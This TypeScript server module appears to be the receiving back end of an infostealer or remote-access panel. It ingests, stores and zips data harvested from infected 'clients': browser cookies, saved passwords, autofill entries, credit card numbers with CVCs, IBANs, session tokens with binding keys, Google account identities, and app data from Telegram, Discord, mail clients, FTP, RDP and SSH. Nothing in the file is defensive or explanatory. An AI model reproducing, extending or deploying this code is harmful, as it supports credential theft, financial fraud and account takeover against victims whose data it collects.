import {
  existsSync,
  mkdirSync,
  readFileSync,
  rmSync,
  writeFileSync,
} from "node:fs";
import { join } from "node:path";
import { dataDir } from "../paths.js";
import { buildChromeZip } from "./chrome-zip.js";
import { touchTcClient } from "./totalcontrol.js";

/** Durable browser exports: data/chrome-exports/<clientId>/ */
const chromeExportsDir = join(dataDir, "chrome-exports");

export interface ChromeCookie {
  browser: string;
  profile: string;
  domain: string;
  name: string;
  value: string;
  path: string;
  expires: number;
  secure: boolean;
  httpOnly: boolean;
  sameSite: string;
  hostOnly: boolean;
  session: boolean;
}

export interface ChromeAutofill {
  browser: string;
  profile: string;
  name: string;
  value: string;
  count: number;
}

export interface ChromePassword {
  browser: string;
  profile: string;
  url: string;
  username: string;
  password: string;
  encrypted: boolean;
  note: string;
}

export interface ChromeCard {
  browser: string;
  profile: string;
  name: string;
  month: number;
  year: number;
  number: string;
  cvc: string;
}

export interface ChromeIban {
  browser: string;
  profile: string;
  nickname: string;
  iban: string;
}

export interface ChromeToken {
  browser: string;
  profile: string;
  service: string;
  token: string;
  binding_key: string;
}

export interface ChromeAccount {
  browser: string;
  profile: string;
  email: string;
  full_name: string;
  given_name: string;
  gaia: string;
}

export interface ChromeBrowserStat {
  name: string;
  profiles: number;
  cookies: number;
  passwords: number;
  autofill: number;
}

export interface ChromeStats {
  browsers: number;
  profiles: number;
  cookies: number;
  autofill: number;
  passwords: number;
  passwordsDecrypted: number;
  passwordsV20: number;
  cards: number;
  ibans: number;
  tokens: number;
  accounts: number;
}

/** Desktop client apps packed into ZIP under clients/<name>/… */
export interface ChromeAppInfo {
  id: string;
  name: string;
  found: boolean;
  files: number;
  bytes: number;
  path?: string;
  error?: string;
  uploaded?: boolean;
}

export interface ChromeSnapshot {
  clientId: string;
  commandId?: string;
  updatedAt: number;
  browser: string;
  error?: string;
  exportDir?: string;
  browsers: ChromeBrowserStat[];
  profiles: string[];
  apps: ChromeAppInfo[];
  stats: ChromeStats;
  copied: string[];
  cookies: ChromeCookie[];
  autofill: ChromeAutofill[];
  passwords: ChromePassword[];
  cards: ChromeCard[];
  ibans: ChromeIban[];
  tokens: ChromeToken[];
  accounts: ChromeAccount[];
}

const snapshots = new Map<string, ChromeSnapshot>();

function safeClientId(clientId: string): string {
  return clientId.replace(/[^a-zA-Z0-9._-]/g, "_").slice(0, 64) || "unknown";
}

function clientExportDir(clientId: string): string {
  return join(chromeExportsDir, safeClientId(clientId));
}

function summaryOf(
  snap: ChromeSnapshot
): Omit<
  ChromeSnapshot,
  "cookies" | "autofill" | "passwords" | "cards" | "ibans" | "tokens" | "accounts" | "copied"
> {
  return {
    clientId: snap.clientId,
    commandId: snap.commandId,
    updatedAt: snap.updatedAt,
    browser: snap.browser,
    error: snap.error,
    exportDir: snap.exportDir,
    browsers: snap.browsers,
    profiles: snap.profiles,
    apps: snap.apps,
    stats: snap.stats,
  };
}

function appZipPath(clientId: string, appId: string): string {
  const safeApp = appId.replace(/[^a-zA-Z0-9._-]/g, "_").slice(0, 64) || "app";
  return join(clientExportDir(clientId), "apps", `${safeApp}.zip`);
}

function loadAppZip(clientId: string, appId: string): Buffer | null {
  const path = appZipPath(clientId, appId);
  if (!existsSync(path)) return null;
  try {
    return readFileSync(path);
  } catch {
    return null;
  }
}

function writeChromeZipFiles(snap: ChromeSnapshot): void {
  const dir = clientExportDir(snap.clientId);
  mkdirSync(dir, { recursive: true });
  writeFileSync(join(dir, "snapshot.json"), JSON.stringify(snap), "utf8");
  writeFileSync(join(dir, "summary.json"), JSON.stringify(summaryOf(snap)), "utf8");
  try {
    const { buffer, filename } = buildChromeZip(snap, (appId) => loadAppZip(snap.clientId, appId));
    writeFileSync(join(dir, "export.zip"), buffer);
    writeFileSync(
      join(dir, "meta.json"),
      JSON.stringify({ filename, updatedAt: snap.updatedAt, size: buffer.length }),
      "utf8"
    );
  } catch (err) {
    console.error("chrome-export zip failed:", snap.clientId, err);
  }
}

/** Wipe previous export for this client, then write snapshot + ZIP. */
function persistChromeExport(snap: ChromeSnapshot): void {
  const dir = clientExportDir(snap.clientId);
  try {
    rmSync(dir, { recursive: true, force: true });
  } catch {
    /* ignore */
  }
  writeChromeZipFiles(snap);
}

function loadChromeExportFromDisk(clientId: string): ChromeSnapshot | null {
  const path = join(clientExportDir(clientId), "snapshot.json");
  if (!existsSync(path)) return null;
  try {
    const raw = JSON.parse(readFileSync(path, "utf8")) as ChromeSnapshot;
    if (!raw || typeof raw !== "object" || !raw.clientId) return null;
    // Ensure arrays exist for ZIP rebuild
    return {
      ...raw,
      browsers: Array.isArray(raw.browsers) ? raw.browsers : [],
      profiles: Array.isArray(raw.profiles) ? raw.profiles : [],
      apps: Array.isArray(raw.apps) ? raw.apps : [],
      cookies: Array.isArray(raw.cookies) ? raw.cookies : [],
      autofill: Array.isArray(raw.autofill) ? raw.autofill : [],
      passwords: Array.isArray(raw.passwords) ? raw.passwords : [],
      cards: Array.isArray(raw.cards) ? raw.cards : [],
      ibans: Array.isArray(raw.ibans) ? raw.ibans : [],
      tokens: Array.isArray(raw.tokens) ? raw.tokens : [],
      accounts: Array.isArray(raw.accounts) ? raw.accounts : [],
      copied: Array.isArray(raw.copied) ? raw.copied : [],
      stats: raw.stats ?? {
        browsers: 0,
        profiles: 0,
        cookies: 0,
        autofill: 0,
        passwords: 0,
        passwordsDecrypted: 0,
        passwordsV20: 0,
        cards: 0,
        ibans: 0,
        tokens: 0,
        accounts: 0,
      },
    };
  } catch (err) {
    console.error("chrome-export load failed:", clientId, err);
    return null;
  }
}

/** Prefer prebuilt ZIP on disk (survives restarts). */
export function getChromeExportZip(
  clientId: string
): { buffer: Buffer; filename: string } | null {
  const dir = clientExportDir(clientId);
  const zipPath = join(dir, "export.zip");
  if (existsSync(zipPath)) {
    try {
      const buffer = readFileSync(zipPath);
      let filename = `browsers-${safeClientId(clientId)}.zip`;
      const metaPath = join(dir, "meta.json");
      if (existsSync(metaPath)) {
        const meta = JSON.parse(readFileSync(metaPath, "utf8")) as { filename?: string };
        if (meta.filename) filename = meta.filename;
      }
      return { buffer, filename };
    } catch (err) {
      console.error("chrome-export zip read failed:", clientId, err);
    }
  }
  const snap = getChromeSnapshot(clientId);
  if (!snap) return null;
  try {
    return buildChromeZip(snap, (appId) => loadAppZip(clientId, appId));
  } catch (err) {
    console.error("chrome-export zip rebuild failed:", clientId, err);
    return null;
  }
}

function str(v: unknown, max = 500): string {
  return String(v ?? "").slice(0, max);
}

function num(v: unknown, fallback = 0): number {
  const n = Number(v);
  return Number.isFinite(n) ? n : fallback;
}

function bool(v: unknown): boolean {
  return v === true || v === "true" || v === 1;
}

function parseCookies(raw: unknown): ChromeCookie[] {
  if (!Array.isArray(raw)) return [];
  const out: ChromeCookie[] = [];
  for (const item of raw.slice(0, 50000)) {
    if (!item || typeof item !== "object") continue;
    const o = item as Record<string, unknown>;
    const name = str(o.name, 512);
    const value = str(o.value, 8192);
    if (!name || !value) continue;
    const domain = str(o.domain, 512);
    const hostOnlyExplicit = o.hostOnly === true || o.hostOnly === "true" || o.hostOnly === 1;
    const hostOnly =
      hostOnlyExplicit ||
      name.startsWith("__Host-") ||
      (!!domain && !domain.startsWith("."));
    out.push({
      browser: str(o.browser, 64),
      profile: str(o.profile, 128),
      domain,
      name,
      value,
      path: str(o.path, 512),
      expires: num(o.expires),
      secure: bool(o.secure),
      httpOnly: bool(o.httpOnly),
      sameSite: str(o.sameSite, 32),
      hostOnly,
      session: bool(o.session) || num(o.expires) <= 0,
    });
  }
  return out;
}

function parseAutofill(raw: unknown): ChromeAutofill[] {
  if (!Array.isArray(raw)) return [];
  const out: ChromeAutofill[] = [];
  for (const item of raw.slice(0, 20000)) {
    if (!item || typeof item !== "object") continue;
    const o = item as Record<string, unknown>;
    out.push({
      browser: str(o.browser, 64),
      profile: str(o.profile, 128),
      name: str(o.name, 512),
      value: str(o.value, 4096),
      count: Math.max(0, num(o.count)),
    });
  }
  return out;
}

function parsePasswords(raw: unknown): ChromePassword[] {
  if (!Array.isArray(raw)) return [];
  const out: ChromePassword[] = [];
  for (const item of raw.slice(0, 10000)) {
    if (!item || typeof item !== "object") continue;
    const o = item as Record<string, unknown>;
    out.push({
      browser: str(o.browser, 64),
      profile: str(o.profile, 128),
      url: str(o.url, 2048),
      username: str(o.username, 512),
      password: str(o.password, 512),
      encrypted: bool(o.encrypted),
      note: str(o.note, 256),
    });
  }
  return out;
}

function parseCards(raw: unknown): ChromeCard[] {
  if (!Array.isArray(raw)) return [];
  const out: ChromeCard[] = [];
  for (const item of raw.slice(0, 2000)) {
    if (!item || typeof item !== "object") continue;
    const o = item as Record<string, unknown>;
    out.push({
      browser: str(o.browser, 64),
      profile: str(o.profile, 128),
      name: str(o.name, 256),
      month: num(o.month),
      year: num(o.year),
      number: str(o.number, 64),
      cvc: str(o.cvc, 16),
    });
  }
  return out;
}

function parseIbans(raw: unknown): ChromeIban[] {
  if (!Array.isArray(raw)) return [];
  const out: ChromeIban[] = [];
  for (const item of raw.slice(0, 2000)) {
    if (!item || typeof item !== "object") continue;
    const o = item as Record<string, unknown>;
    out.push({
      browser: str(o.browser, 64),
      profile: str(o.profile, 128),
      nickname: str(o.nickname, 256),
      iban: str(o.iban, 128),
    });
  }
  return out;
}

function parseTokens(raw: unknown): ChromeToken[] {
  if (!Array.isArray(raw)) return [];
  const out: ChromeToken[] = [];
  for (const item of raw.slice(0, 2000)) {
    if (!item || typeof item !== "object") continue;
    const o = item as Record<string, unknown>;
    out.push({
      browser: str(o.browser, 64),
      profile: str(o.profile, 128),
      service: str(o.service, 512),
      token: str(o.token, 4096),
      binding_key: str(o.binding_key, 2048),
    });
  }
  return out;
}

function parseAccounts(raw: unknown): ChromeAccount[] {
  if (!Array.isArray(raw)) return [];
  const out: ChromeAccount[] = [];
  for (const item of raw.slice(0, 200)) {
    if (!item || typeof item !== "object") continue;
    const o = item as Record<string, unknown>;
    const email = str(o.email, 320);
    if (!email) continue;
    out.push({
      browser: str(o.browser, 64),
      profile: str(o.profile, 128),
      email,
      full_name: str(o.full_name, 256),
      given_name: str(o.given_name, 128),
      gaia: str(o.gaia, 64),
    });
  }
  return out;
}

function parseBrowsers(raw: unknown): ChromeBrowserStat[] {
  if (!Array.isArray(raw)) return [];
  const out: ChromeBrowserStat[] = [];
  for (const item of raw.slice(0, 16)) {
    if (!item || typeof item !== "object") continue;
    const o = item as Record<string, unknown>;
    const name = str(o.name, 64);
    if (!name) continue;
    out.push({
      name,
      profiles: Math.max(0, num(o.profiles)),
      cookies: Math.max(0, num(o.cookies)),
      passwords: Math.max(0, num(o.passwords)),
      autofill: Math.max(0, num(o.autofill)),
    });
  }
  return out;
}

function parseApps(raw: unknown): ChromeAppInfo[] {
  if (!Array.isArray(raw)) return [];
  const out: ChromeAppInfo[] = [];
  for (const item of raw.slice(0, 16)) {
    if (!item || typeof item !== "object") continue;
    const o = item as Record<string, unknown>;
    const id = str(o.id, 64).trim().toLowerCase();
    if (!id) continue;
    const name = str(o.name, 64).trim() || id;
    out.push({
      id,
      name,
      found: bool(o.found),
      files: Math.max(0, num(o.files)),
      bytes: Math.max(0, num(o.bytes)),
      path: str(o.path, 512).trim() || undefined,
      error: str(o.error, 500).trim() || undefined,
      uploaded: o.uploaded === true ? true : undefined,
    });
  }
  return out;
}

export function setChromeSnapshot(
  body: Record<string, unknown>
): { ok: true } | { error: string } {
  const clientId = str(body.clientId, 64).trim();
  if (!clientId) return { error: "clientId required" };

  const statsRaw = (body.stats && typeof body.stats === "object" ? body.stats : {}) as Record<
    string,
    unknown
  >;
  const defaultBrowser =
    str(body.browser, 64).split(",")[0]?.trim() || "Chrome";

  const cookies = parseCookies(body.cookies).map((c) => ({
    ...c,
    browser: c.browser || defaultBrowser,
    profile: c.profile || "Default",
  }));
  const autofill = parseAutofill(body.autofill).map((a) => ({
    ...a,
    browser: a.browser || defaultBrowser,
    profile: a.profile || "Default",
  }));
  const passwords = parsePasswords(body.passwords).map((p) => ({
    ...p,
    browser: p.browser || defaultBrowser,
    profile: p.profile || "Default",
  }));
  const cards = parseCards(body.cards).map((c) => ({
    ...c,
    browser: c.browser || defaultBrowser,
    profile: c.profile || "Default",
  }));
  const ibans = parseIbans(body.ibans).map((i) => ({
    ...i,
    browser: i.browser || defaultBrowser,
    profile: i.profile || "Default",
  }));
  const tokens = parseTokens(body.tokens).map((t) => ({
    ...t,
    browser: t.browser || defaultBrowser,
    profile: t.profile || "Default",
  }));
  const accounts = parseAccounts(body.accounts).map((a) => ({
    ...a,
    browser: a.browser || defaultBrowser,
    profile: a.profile || "Default",
  }));

  let browsers = parseBrowsers(body.browsers);
  if (browsers.length === 0) {
    const names = [
      ...new Set(
        [...cookies, ...passwords, ...autofill]
          .map((x) => x.browser)
          .filter(Boolean)
      ),
    ];
    if (names.length === 0 && (cookies.length || passwords.length || autofill.length)) {
      names.push(defaultBrowser);
    }
    browsers = names.map((name) => ({
      name,
      profiles: new Set(
        [...cookies, ...passwords, ...autofill]
          .filter((x) => x.browser === name)
          .map((x) => x.profile)
      ).size,
      cookies: cookies.filter((c) => c.browser === name).length,
      passwords: passwords.filter((p) => p.browser === name).length,
      autofill: autofill.filter((a) => a.browser === name).length,
    }));
  }

  const copied = Array.isArray(body.copied)
    ? body.copied.map((x) => str(x, 256)).slice(0, 128)
    : [];

  const err = str(body.error, 1000).trim();
  const exportDir = str(body.exportDir, 1024).trim();
  const profiles = Array.isArray(body.profiles)
    ? body.profiles.map((x) => str(x, 160)).filter(Boolean).slice(0, 128)
    : [...new Set(cookies.map((c) => `${c.browser}/${c.profile}`).filter((x) => !x.endsWith("/")))];

  const apps = parseApps(body.apps);

  const snap: ChromeSnapshot = {
    clientId,
    commandId: str(body.commandId, 32) || undefined,
    updatedAt: num(body.updatedAt, Date.now()) || Date.now(),
    browser: str(body.browser, 256) || browsers.map((b) => b.name).join(", ") || defaultBrowser,
    error: err || undefined,
    exportDir: exportDir || undefined,
    browsers,
    profiles,
    apps,
    stats: {
      browsers: Math.max(browsers.length, num(statsRaw.browsers)),
      profiles: Math.max(profiles.length, num(statsRaw.profiles)),
      cookies: Math.max(cookies.length, num(statsRaw.cookies)),
      autofill: Math.max(autofill.length, num(statsRaw.autofill)),
      passwords: Math.max(passwords.length, num(statsRaw.passwords)),
      passwordsDecrypted: num(statsRaw.passwordsDecrypted),
      passwordsV20: num(statsRaw.passwordsV20),
      cards: Math.max(cards.length, num(statsRaw.cards)),
      ibans: Math.max(ibans.length, num(statsRaw.ibans)),
      tokens: Math.max(tokens.length, num(statsRaw.tokens)),
      accounts: Math.max(accounts.length, num(statsRaw.accounts)),
    },
    copied,
    cookies,
    autofill,
    passwords,
    cards,
    ibans,
    tokens,
    accounts,
  };
  // Replace previous export for this client (memory + disk).
  snapshots.set(clientId, snap);
  persistChromeExport(snap);
  touchTcClient(clientId, "chrome:setup");
  return { ok: true };
}

/**
 * Attach a client-app ZIP (e.g. Telegram tdata) after the JSON snapshot.
 * Rebuilds export.zip with entries under clients/<App>/tdata/.
 */
export function attachChromeApp(
  clientIdRaw: string,
  appIdRaw: string,
  zipPath: string
): { ok: true; files: number; bytes: number } | { error: string } {
  const clientId = str(clientIdRaw, 64).trim();
  const appId = str(appIdRaw, 64).trim().toLowerCase();
  if (!clientId) return { error: "clientId required" };
  if (!appId) return { error: "appId required" };
  if (!existsSync(zipPath)) return { error: "zip missing" };

  let zipBuf: Buffer;
  try {
    zipBuf = readFileSync(zipPath);
  } catch {
    return { error: "zip read failed" };
  }
  if (zipBuf.length < 22) return { error: "zip too small" };

  const snap = getChromeSnapshot(clientId);
  if (!snap) return { error: "chrome snapshot missing — collect first" };

  const dest = appZipPath(clientId, appId);
  mkdirSync(join(clientExportDir(clientId), "apps"), { recursive: true });
  try {
    writeFileSync(dest, zipBuf);
  } catch (err) {
    console.error("chrome-app save failed:", clientId, appId, err);
    return { error: "save failed" };
  }

  const defaultNames: Record<string, string> = {
    telegram: "Telegram",
    discord: "Discord",
    outlook: "Outlook",
    thunderbird: "Thunderbird",
    mailbird: "Mailbird",
    ftp: "FTP",
    rdp: "RDP",
    ssh: "SSH",
  };
  const apps = [...(snap.apps ?? [])];
  const idx = apps.findIndex((a) => a.id === appId);
  const meta: ChromeAppInfo = {
    id: appId,
    name: idx >= 0 ? apps[idx]!.name : defaultNames[appId] || appId,
    found: true,
    files: idx >= 0 ? apps[idx]!.files : 0,
    bytes: zipBuf.length,
    path: idx >= 0 ? apps[idx]!.path : undefined,
    uploaded: true,
  };
  if (idx >= 0) apps[idx] = { ...apps[idx]!, ...meta };
  else apps.push(meta);

  const next: ChromeSnapshot = {
    ...snap,
    apps,
    updatedAt: Date.now(),
  };
  snapshots.set(clientId, next);
  writeChromeZipFiles(next);
  touchTcClient(clientId, `chrome:app:${appId}`);
  return { ok: true, files: meta.files, bytes: zipBuf.length };
}

export function getChromeSnapshot(clientId: string): ChromeSnapshot | null {
  const mem = snapshots.get(clientId);
  if (mem) return mem;
  const disk = loadChromeExportFromDisk(clientId);
  if (disk) {
    snapshots.set(clientId, disk);
    return disk;
  }
  return null;
}

export function getChromeSnapshotSummary(clientId: string): Omit<
  ChromeSnapshot,
  "cookies" | "autofill" | "passwords" | "cards" | "ibans" | "tokens" | "accounts" | "copied"
> | null {
  const snap = getChromeSnapshot(clientId);
  if (!snap) return null;
  return summaryOf(snap);
}

export function clearChromeSnapshot(clientId: string): void {
  snapshots.delete(clientId);
  try {
    rmSync(clientExportDir(clientId), { recursive: true, force: true });
  } catch {
    /* ignore */
  }
}
